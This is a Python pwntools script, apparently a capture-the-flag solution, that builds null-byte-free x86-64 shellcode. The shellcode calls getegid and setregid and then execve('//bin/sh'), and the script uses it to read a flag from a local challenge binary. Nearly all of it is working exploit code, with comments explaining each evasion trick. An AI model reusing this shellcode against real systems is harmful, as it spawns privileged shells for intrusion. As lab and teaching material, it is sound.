from pwn import *
import re

context.arch = 'amd64'

# To prevent null bytes in 64-bit, I used the push/pop trick for syscall 108
#   instead of a direct mov to RAX, then executed the syscall to get the EGID.

# I moved the resulting ID into RDI and RSI. To keep the shellcode non-zero
#   while setting up setregid(), I used push/pop $114 to load the syscall
#   number into RAX before triggering the syscall.

# For the shell execution, I cleared RDX using xor to avoid nulls and pushed
#   it as the null terminator. I loaded the string "//bin/sh" into RBX using
#   movabs, which contains no zeros,
#   and pushed it to the stack.

# I then moved the stack pointer (RSP) into RDI to point to the path.
#   Finally, I cleared RSI using xor and used the push/pop trick for
#   syscall 59 to execute execve() without any null bytes in the machine code.

shellcode = '''
    .att_syntax
    .att_mnemonic
    
    push $108
    pop %rax
    syscall

    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    xor %rdx, %rdx
    push %rdx
    movabs $0x68732f6e69622f2f, %rbx
    push %rbx
    
    mov %rsp, %rdi
    xor %rsi, %rsi
    push $59
    pop %rax
    syscall
'''

shellcode_bytes = asm(shellcode)

with open('shellcode.bin', 'wb') as f:
    f.write(shellcode_bytes)

io = process('./nonzero-shellcode-64')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
